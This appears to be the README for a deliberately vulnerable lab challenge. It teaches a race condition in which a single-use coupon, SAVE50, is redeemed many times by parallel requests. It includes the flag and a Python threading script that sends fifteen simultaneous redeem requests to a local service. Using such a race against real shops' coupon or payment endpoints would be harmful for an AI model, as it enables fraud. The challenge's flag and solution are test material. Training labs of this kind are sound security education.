# Race Condition — Easy (Single-Use Coupon TOCTOU)
**Port:** 10501 | **Stack:** Node.js

## Real-World Context
Dropbox HackerOne — "race condition when redeeming coupon codes." The check (used?) and write (mark used) are two separate steps with an async gap between them.

## Objective
Coupon `SAVE50` should be redeemable once. Race 10+ parallel requests to redeem it multiple times.
Flag: `FLAG{race_condition_easy_ok}`

## Tools
- **Burp Suite "send group in parallel"** / Turbo Intruder — the intended tool
- **Browser console** — the UI's "Race it" button fires 10 simultaneous fetch() calls

## Curl Hints
```bash
python3 -c "
import urllib.request, json, threading
def redeem():
    req = urllib.request.Request('http://localhost:10501/api/redeem',
        data=b'code=SAVE50&user=attacker',
        headers={'Content-Type': 'application/x-www-form-urlencoded'})
    with urllib.request.urlopen(req) as r: print(json.loads(r.read()).get('flag',''))
threads = [threading.Thread(target=redeem) for _ in range(15)]
for t in threads: t.start()
for t in threads: t.join()
"
```
